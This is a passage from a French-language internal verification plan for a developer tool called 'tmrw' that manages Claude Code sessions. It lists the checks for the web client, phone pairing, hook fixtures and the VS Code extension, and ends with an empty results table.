  avec un collecteur local, une session émet des spans ; agent teams : `tmrw --teammate-mode tmux` crée un panneau par coéquipier ;
  `tmrw --chrome` pilote Chromium (naviguer vers une page et lire son titre) ; VS Code/JetBrains : installer l'extension,
  ouvrir un chat ; Slack, GitLab CI, dictée : un essai chacun. Consigner chaque preuve dans le tableau de suivi.
- Prérequis : GitHub, Chromium, tmux, collecteur OTel, VS Code, JetBrains, Slack, GitLab, micro : n'essayer que ceux déclarés « fait ».

**T7.4 Bascule dans l'inbox.** Proposée quand toutes les lignes de la matrice sont « fait » ou « remplacé », jamais avant.
- Vérif : *main*. `docs/internal/parity-totals.sh` : « à faire » > 0 ⇒ aucune proposition de bascule dans l'inbox (cockpit vide de ce type) ;
  sur une copie de `docs/internal/parity.md` où toutes les lignes sont « fait » ou « remplacé » (config de test), la proposition apparaît.
- Prérequis : daemon.

## W : client web (`docs/internal/specs/2-web.md`)

Parcours dans Chromium, `tmrw web`, puis voir `bench/README.md` pour les données de test. À chaque page : thème clair et sombre,
390 px de large (§ 8), console du navigateur sans erreur.

**W1 Vue (accueil, § 5.1).** Cockpit : à décider, en cours, livré, coût, cache ; mêmes chiffres que le TUI (T4.5).
- Vérif : *main*. Prérequis : daemon, données (quelques sessions).

**W2 Objectifs et tickets (§ 5.2 à 5.4).** Création, avancée, tickets d'un objectif, annulation (§ 6.2).
- Vérif : *main* : créer un objectif, deux tickets, en livrer un, annuler une suppression ; le TUI reflète les changements.

**W3 Sessions et session (§ 5.5, 5.6).** Liste, ouverture, conversation en streaming, saisie unique (§ 6.1), file d'attente.
- Vérif : *main* : ouvrir une session en cours, envoyer un message (diffusé au TUI), `tmrw queue` ajoute un message livré au point sûr.

**W4 Nouvelle session et code (§ 5.7, 5.8).** Lancement d'une session depuis le web, espace projet.
- Vérif : *main* : lancer une session, la voir dans `tmrw agents` ; parcourir un fichier dans la page Code.

**W5 Capacité, journal, réglages, système (§ 5.12 à 5.15).** Quotas, journal d'audit (`tmrw audit`), réglages portée par projet, état système.
- Vérif : *main* : comparer chaque page avec la commande CLI équivalente ; changer un réglage, le voir dans `tmrw debug config`.

**W6 Téléphone et appairage (§ 8, § 6.4).** Mise en page mobile, notifications, appairage par QR (`tmrw web pair`).
- Vérif : *main* : téléphone réel par Tailscale ou tunnel SSH ; inbox répondue depuis le téléphone ; notification reçue.
- Prérequis : téléphone, Tailscale ou SSH.

**W7 Construction du client.** `pnpm -C web/app check` vert, types générés à jour.
- Vérif : *auto lourd* `t7-w-webcheck.sh`.

## Preuves que l'utilisateur lance (décision du 2026-12-04)

- **l.400, fixtures des hooks interactifs.** `bench/verif/record-hooks.sh prepare <dossier>` prépare un projet jetable et
  dit quoi faire dans `claude` (permission refusée, attente, tâche, worktree, fichier modifié, `/model`) ; puis
  `bench/verif/record-hooks.sh collect <dossier>` anonymise et copie les entrées dans
  `crates/tmrw-hooks/tests/fixtures/claude-real`. Rendre le diff de ce dossier.
- **l.607, extension VS Code.** Dans VS Code avec l'extension Claude Code : réglage « Claude Process Wrapper » (`claudeProcessWrapper`) sur
  le chemin de `target/release/tmrw` ; ouvrir le panneau Claude, envoyer « lis README.md et propose une ligne de plus » ;
  le diff s'ouvre dans l'éditeur, l'accepter ; sélectionner trois lignes puis demander « que fait la sélection ? » ;
  `@README.md` dans le prompt. Rendre une capture du diff et la sortie de `tmrw logs` ou du journal de la session.
- **l.623, critère T6.4.** `TMRW_REMOTE=build-host bench/verif/t6-4-remote.sh` ; rendre sa sortie.

## Tableau de suivi

| Critère | Résultat | Date | Note |
|---|---|---|---|
| T1.1 | | | |
| T1.2 | | | |
| T1.3 | | | |
| T1.4 | | | |
| T1.5 | | | |
| T2.1 | | | |
| T2.2 | | | |
| T2.3 | | | |
| T2.4 | | | |
| T2.5 | | | |
| T2.6 | | | |
| T2.7 | | | |
| T2.8 | | | |
| T2.9 | | | |
| T2.10 | | | |
| T2.11 | | | |
| T2.12 | | | |
| T2.13 | | | |
| T2.14 | | | |
| T2.15 | | | |
| T2.16 | | | |
| T2.17 | | | |
| T3.1 | | | |
| T3.2 | | | |
| T3.3 | | | |
| T3.4 | | | |
| T3.5 | | | |
| T3.6 | | | |
| T3.7 | | | |
| T3.8 | | | |
| T4.1 | | | |
| T4.2 | | | |
| T4.3 | | | |
| T4.4 | | | |
| T4.5 | | | |
| T4.6 | | | |
| T4.7 | | | |
| T4.8 | | | |
| T4.9 | | | |
| T4.10 | | | |
| T4.11 | | | |
| T4.12 | | | |
| T5.1 | | | |
| T5.2 | | | |
| T5.3 | | | |
| T5.4 | | | |
| T6.1 | | | |
| T6.2 | | | |
| T6.3 | | | |
| T6.4 | | | |
| T6.5 | | | |
| T6.6 | | | |
| T7.1 | | | |
| T7.2 | | | |
| T7.3 | | | |
| T7.4 | | | |
| W1 | | | |
| W2 | | | |
| W3 | | | |
| W4 | | | |
| W5 | | | |
| W6 | | | |
| W7 | | | |
